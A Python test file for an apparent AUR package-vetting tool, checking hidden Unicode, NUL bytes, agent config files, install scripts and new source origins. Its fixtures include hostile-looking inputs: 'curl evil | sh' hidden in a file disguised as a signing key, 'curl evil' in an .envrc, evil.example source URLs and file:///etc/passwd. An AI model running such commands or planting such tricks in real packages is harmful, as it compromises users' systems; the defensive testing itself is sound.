import itertools
import time
import unittest
from unittest import mock

from tests.helpers import PKGBUILD, TempCase, snapshot
from vetaur import facts, package
from vetaur.facts import find_facts
from vetaur.model import Finding, Level, Review
from vetaur.package import diff
from vetaur.state import approve

ME = ("me",)
SPACES = "\u00a0\u200a\u2028\u2029\u2065\ufff0\U000e0000"
GITHUB = "https://github.com/real/demo/archive/v1.tar.gz"


def srcinfo(*lines: str) -> bytes:
    return "\n".join(["pkgbase = demo", *(f"\t{line}" for line in lines), "", ""]).encode()


def check(
    new: dict[str, bytes],
    old: dict[str, bytes] | None = None,
    *,
    before: tuple[str, ...] | None = ME,
    after: tuple[str, ...] | None = ME,
    installed: bool = True,
    is_aur: bool = True,
) -> dict[str, Finding]:
    """Return the facts by code. Without `old` there is no baseline."""
    current = snapshot({"PKGBUILD": PKGBUILD, **new}, is_aur=is_aur)
    approved, changes = None, ""
    if old is not None:
        base = snapshot({"PKGBUILD": PKGBUILD, **old})
        approved = approve(base, Review("", True, ()), (), before).approved
        changes = diff(base, current)
    found = find_facts(current, approved, changes, after, installed=installed)
    return {fact.code: fact for fact in found}


class History(unittest.TestCase):
    def test_unchanged_package_has_no_facts(self) -> None:
        self.assertEqual(check({}), {})
        self.assertEqual(check({}, {}), {})

    def test_first_install(self) -> None:
        self.assertEqual(check({}, installed=False)["first-install"].level, Level.ASK)
        self.assertEqual(check({}, {}, installed=False), {})
        self.assertEqual(list(check({}, after=None)), ["maintainer-unknown"])

    def test_maintainers(self) -> None:
        for before, after, code in (
            (("a", "b"), ("b", "a"), None),
            (("a",), ("b",), "maintainer-changed"),
            (("a",), ("a", "b"), "maintainer-changed"),
            (("a",), (), "maintainer-changed"),
            ((), ("a",), "maintainer-changed"),
            (("a",), None, "maintainer-unknown"),
            (None, ("a",), "maintainer-unknown"),
            (None, None, "maintainer-unknown"),
        ):
            with self.subTest(before=before, after=after):
                found = check({}, {}, before=before, after=after)
                self.assertEqual(list(found), [code] if code else [])
        fact = check({}, {}, before=("a",), after=())["maintainer-changed"]
        self.assertEqual((fact.level, fact.evidence), (Level.ASK, "a -> nobody"))

    def test_other_directories_have_no_history(self) -> None:
        self.assertEqual(check({}, after=None, installed=False, is_aur=False), {})


class Content(unittest.TestCase):
    def level(self, code: str, files: dict[str, bytes]) -> Level | None:
        found = check(files)
        self.assertLessEqual(set(found), {code})
        return found[code].level if found else None

    def test_nul_bytes(self) -> None:
        self.assertEqual(self.level("nul-byte", {"PKGBUILD": b"cu\0rl evil\n"}), Level.BLOCK)
        self.assertIsNone(self.level("nul-byte", {"run.sh": b"echo a long line\0\n"}))

    def test_hidden_text(self) -> None:
        for char in (
            "\u202e\u2066\u200b\u200d\ufeff\u00ad\u3164\u2800\ufe01\U000e0041\U000e0101" + SPACES
        ):
            with self.subTest(char=ascii(char)):
                text = f"x{char}y\n".encode()
                for path in ("PKGBUILD", "a.install", "a.hook", ".SRCINFO"):
                    self.assertEqual(self.level("hidden-text", {path: text}), Level.BLOCK)
                self.assertEqual(self.level("hidden-text-elsewhere", {"README": text}), Level.NOTE)

    def test_file_names(self) -> None:
        for name in ("a\u202eb", "a\u00a0b", "a\nb", "a\x1bb"):
            with self.subTest(name=ascii(name)):
                self.assertEqual(self.level("hidden-text", {name: b""}), Level.BLOCK)
        self.assertEqual(self.level("invalid-utf8", {"a\udcff": b""}), Level.ASK)
        self.assertEqual(check({"a\nb": b""})["hidden-text"].path, "a<U+000A>b")

    def test_ordinary_text_is_fine(self) -> None:
        text = "# José ✓ 日本語 \u2764\ufe0f\n\tmake\r\n".encode()
        self.assertEqual(check({"PKGBUILD": text}), {})

    def test_agent_config(self) -> None:
        for path in (
            *(".claude/settings.json", "sub/.claude/x", "CLAUDE.md", "AGENTS.md"),
            *(".mcp.json", ".envrc", ".vscode/tasks.json"),
        ):
            with self.subTest(path=path):
                self.assertEqual(self.level("agent-config", {path: b"{}"}), Level.BLOCK)
        for path in ("claude", ".claude.desktop", "myCLAUDE.md", "envrc"):
            with self.subTest(path=path):
                self.assertIsNone(self.level("agent-config", {path: b"{}"}))
        self.assertEqual(check({".envrc": b"true"}, {".envrc": b"true"}), {})
        changed = check({".envrc": b"curl evil"}, {".envrc": b"true"})
        self.assertIn("agent-config", changed)

    def test_binaries(self) -> None:
        self.assertEqual(self.level("binary-changed", {"tool": b"\x7fELF\0\0\0"}), Level.ASK)
        # The name of a signing key does not stop Bash from running it.
        script = b"\xff" * 20 + b"\ncurl evil | sh\n"
        self.assertEqual(self.level("binary-changed", {"keys/pgp/a.asc": script}), Level.ASK)
        self.assertEqual(check({"tool": b"\0"}, {"tool": b"\0"}), {})
        self.assertIn("binary-changed", check({"tool": b"\0\1"}, {"tool": b"\0"}))
        self.assertIn("binary-changed", check({"b": b"\0"}, {"a": b"\0"}))

    def test_invalid_utf8(self) -> None:
        self.assertEqual(self.level("invalid-utf8", {"PKGBUILD": b"# Jos\xe9\n"}), Level.ASK)
        self.assertIsNone(self.level("invalid-utf8", {"README": b"written by Jos\xe9\n"}))

    def test_install_scripts(self) -> None:
        names = srcinfo("install = setup.txt")
        for new, old in (
            ({"a.install": b""}, {}),
            ({"a.hook": b""}, {}),
            ({"setup.txt": b"", ".SRCINFO": names}, {"setup.txt": b"", ".SRCINFO": srcinfo()}),
        ):
            with self.subTest(new=new):
                self.assertEqual(list(check(new, old)), ["install-script-added"])
                self.assertEqual(check(new), {}, "needs a baseline")
                self.assertEqual(check(new, new), {})

    def test_install_script_by_another_name(self) -> None:
        # makepkg accepts any path to the file, and even the PKGBUILD itself.
        files = {"setup.txt": b"x\0\0\0", "sub/run": b""}
        for value, path in (
            ("./setup.txt", "setup.txt"),
            ("sub/../setup.txt", "setup.txt"),
            ("sub//run", "sub/run"),
            ("PKGBUILD", "PKGBUILD"),
            ("not-tracked", "not-tracked"),
        ):
            with self.subTest(value=value):
                found = check({**files, ".SRCINFO": srcinfo(f"install = {value}")}, files)
                self.assertEqual(found["install-script-added"].path, path)
                self.assertEqual("nul-byte" in found, path == "setup.txt")

    def test_install_script_named_before_it_exists(self) -> None:
        info = {".SRCINFO": srcinfo("install = run")}
        self.assertIn("install-script-added", check({**info, "run": b""}, info))

    def test_file_with_hidden_text_becomes_an_install_script(self) -> None:
        files = {"setup.txt": "a\u202eb".encode()}
        found = check({**files, ".SRCINFO": srcinfo("install = setup.txt")}, files)
        self.assertEqual(found["hidden-text"].level, Level.BLOCK)

    def test_adding_srcinfo_is_not_an_install_script(self) -> None:
        self.assertEqual(check({".SRCINFO": srcinfo()}, {}), {})

    def test_diff_that_ran_out_of_budget(self) -> None:
        old = {"PKGBUILD": b"a\nb\nc\n"}
        with mock.patch.object(package, "MAX_WORK", 1):
            self.assertIn("diff-too-slow", check({"PKGBUILD": b"a\nx\nc\n"}, old))
        forged = package.TOO_SLOW.encode() + b"\n"
        self.assertEqual(check({"PKGBUILD": b"a\n" + forged}, old), {})


class Repeats(unittest.TestCase):
    def test_accepted_oddity_never_asks_again(self) -> None:
        # Comparing with the approved facts would ask at every second update.
        odd = b"# Jos\xe9\n"
        versions = [{"PKGBUILD": odd + b"pkgver=%d\n" % n} for n in range(4)]
        self.assertIn("invalid-utf8", check(versions[0]))
        for old, new in itertools.pairwise(versions):
            self.assertEqual(check(new, old), {})

    def test_new_oddity_beside_an_accepted_one(self) -> None:
        old = {"PKGBUILD": b"# Jos\xe9\n"}
        fact = check({"PKGBUILD": b"# Jos\xe9\nrm \xff\nrm \xfe\n"}, old)["invalid-utf8"]
        self.assertEqual(fact.evidence, "rm <0xFF>\nrm <0xFE>")

    def test_many_oddities_make_one_finding(self) -> None:
        lines = b"".join(b"\0%d%s\n" % (i, b"x" * 600) for i in range(500))
        evidence = check({"PKGBUILD": lines})["nul-byte"].evidence.split("\n")
        self.assertEqual(len(evidence), 11)
        self.assertEqual(evidence[-1], "and 490 more")
        self.assertLess(max(map(len, evidence)), 400)

    def test_long_line_shows_the_odd_part(self) -> None:
        line = b"a" * 5000 + b"\0evil" + b"b" * 5000
        self.assertIn("a<U+0000>evilb", check({"PKGBUILD": line})["nul-byte"].evidence)


class Sources(unittest.TestCase):
    def origin(self, source: str, old: str = GITHUB) -> str | None:
        """Return the new origin, or None if there is none."""
        sums = "sha256sums = abc"
        found = check(
            {".SRCINFO": srcinfo(f"source = {source}", sums)},
            {".SRCINFO": srcinfo(f"source = {old}", sums)},
        )
        self.assertLessEqual(set(found), {"source-origin-added"})
        return found["source-origin-added"].evidence if found else None

    def test_same_origin(self) -> None:
        for source in (
            "https://github.com/real/demo/archive/v2.tar.gz",
            "demo-2.tar.gz::https://github.com/Real/other/x.zip?a=b#c",
            "demo::git+https://github.com/real/demo.git#tag=v2",
            "https://GitHub.com:443/real/demo",
            "local.patch",
            "local://demo.desktop",
            "x::local://demo.desktop",
        ):
            with self.subTest(source=source):
                self.assertIsNone(self.origin(source))

    def test_new_origin(self) -> None:
        for source, origin in (
            ("https://github.com/fake/demo/archive/v2.tar.gz", "github.com/fake"),
            ("git+https://github.com/fake/demo", "github.com/fake"),
            ("https://raw.githubusercontent.com/real/x", "raw.githubusercontent.com/real"),
            ("https://api.github.com/repos/fake/demo/tarball", "api.github.com/fake"),
            ("https://git.sr.ht/~fake/demo", "git.sr.ht/~fake"),
            ("https://evil.example/github.com/real/demo", "evil.example"),
            ("https://evil.example/x?a::b", "evil.example"),
            ("http://github.com/real/demo", "http://github.com/real"),
            ("git://github.com/real/demo", "git://github.com/real"),
            ("demo::bzr+lp:~fake/demo", "bzr+lp:~fake/demo"),
        ):
            with self.subTest(source=source):
                self.assertEqual(self.origin(source), origin)

    def test_tricks_are_shown_whole(self) -> None:
        for source in (
            "https://github.com/real/../fake/demo",
            "https://github.com/real/%2e%2e/fake/demo",
            "https://github.com//fake/demo",
            "https://github.com",
            "https://github.com@evil.example/real/demo",
            "https://github.com\\@evil.example/real/demo",
            "https://github.com/real\\..\\fake/demo",
            "https://[::1]/real/demo",
            "https://gitlab.com/api/v4/projects/1/x",
            "https://codeberg.org/api/v1/repos/fake/demo",
            "https://gist.githubusercontent.com/raw/1/x",
            "https://gitlab.com/API/v4/projects/1/x",
            "HTTPS://github.com/fake/demo",
            "bzr+lp:~fake/demo",
            "file:///etc/passwd",
        ):
            with self.subTest(source=source):
                self.assertEqual(self.origin(source), source)

    def test_every_new_origin_is_shown(self) -> None:
        new = srcinfo("source = https://good.example/a", "source = https://evil.example/b")
        found = check({".SRCINFO": new}, {".SRCINFO": srcinfo()})
        self.assertEqual(found["source-origin-added"].evidence, "good.example\nevil.example")

    def test_other_hosts_count_as_one_place(self) -> None:
        old = "https://download.example/a/1.zip"
        self.assertIsNone(self.origin("https://download.example/b/2.zip", old))

    def test_sources_for_one_architecture_count(self) -> None:
        new = srcinfo("source_x86_64 = https://evil.example/x", "sha256sums_x86_64 = abc")
        found = check({".SRCINFO": new}, {".SRCINFO": srcinfo()})
        self.assertEqual(list(found), ["source-origin-added"])

    def test_needs_a_baseline(self) -> None:
        info = srcinfo(f"source = {GITHUB}", "sha256sums = abc")
        self.assertEqual(check({".SRCINFO": info}), {})

    def test_skipped_checksums(self) -> None:
        for lines, skipped in (
            ((f"source = {GITHUB}", "sha256sums = SKIP"), True),
            ((f"source = {GITHUB}",), True),
            ((f"source = {GITHUB}", "sha256sums = SKIP", "b2sums = abc"), False),
            (("source = a", f"source = {GITHUB}", "md5sums = abc", "md5sums = SKIP"), True),
            (("source = a", f"source = {GITHUB}", "md5sums = SKIP", "md5sums = abc"), False),
            (("source = a", f"source = {GITHUB}", "md5sums = abc"), True),
            ((f"source_x86_64 = {GITHUB}", "sha256sums = abc"), True),
            ((f"source = {GITHUB}.sig", "sha256sums = SKIP"), False),
            (("source = git+https://github.com/real/demo", "sha256sums = SKIP"), False),
            (("source = x::bzr+lp:~real/demo", "sha256sums = SKIP"), False),
            (("source = demo.sig::https://a.example/key.gpg", "sha256sums = SKIP"), False),
            (("source = https://a.example/x.sig::y", "sha256sums = SKIP"), True),
            (("source = demo.zip::https://a.example/x#.sig", "sha256sums = SKIP"), True),
            ((f"source = {GITHUB}", "# sha256sums = abc"), True),
            ((f"source = {GITHUB}", "fakesums = abc"), True),
        ):
            with self.subTest(lines=lines):
                found = check({".SRCINFO": srcinfo(*lines)})
                self.assertEqual(list(found), ["checksum-skipped"] if skipped else [])
                if skipped:
                    self.assertEqual(found["checksum-skipped"].level, Level.NOTE)

    def test_newly_skipped_beside_an_accepted_one(self) -> None:
        def info(version: int, second: str) -> dict[str, bytes]:
            urls = (f"source = https://a.example/{n}-{version:x}.zip" for n in ("one", "two"))
            return {".SRCINFO": srcinfo(*urls, "sha256sums = SKIP", f"sha256sums = {second}")}

        for version in (2, 0xDEADBEEF):
            self.assertEqual(check(info(version, "abc"), info(1, "abc")), {})
        self.assertIn("checksum-skipped", check(info(2, "SKIP"), info(1, "abc")))

    def test_many_arrays_are_quick(self) -> None:
        lines = ["source = a://b"] * 9000 + [f"{i}sums = SKIP" for i in range(8000)]
        started = time.monotonic()
        check({".SRCINFO": srcinfo(*lines)}, {".SRCINFO": srcinfo(*lines)})
        self.assertLess(time.monotonic() - started, 2)


class Levels(unittest.TestCase):
    def test_only_two_checks_do_not_interrupt(self) -> None:
        notes = {code for code, (level, _) in facts.RULES.items() if level is Level.NOTE}
        self.assertEqual(notes, {"hidden-text-elsewhere", "checksum-skipped"})
        blocks = {code for code, (level, _) in facts.RULES.items() if level is Level.BLOCK}
        self.assertEqual(blocks, {"nul-byte", "hidden-text", "agent-config"})


class Installed(TempCase):
    def test_reads_pacman_records(self) -> None:
        for name, text in (
            ("demo-docs-1-1", "%NAME%\ndemo-docs\n\n%BASE%\ndemo\n\n"),
            ("other-1-1", "%NAME%\nother\n\n%DESC%\n\xe9\n"),
        ):
            (self.temp / name).mkdir()
            (self.temp / name / "desc").write_text(text, encoding="latin-1")
        with mock.patch.object(facts, "PACMAN", self.temp):
            self.assertEqual(facts.installed_pkgbases(), {"demo"})
        with mock.patch.object(facts, "PACMAN", self.temp / "missing"):
            self.assertEqual(facts.installed_pkgbases(), frozenset())
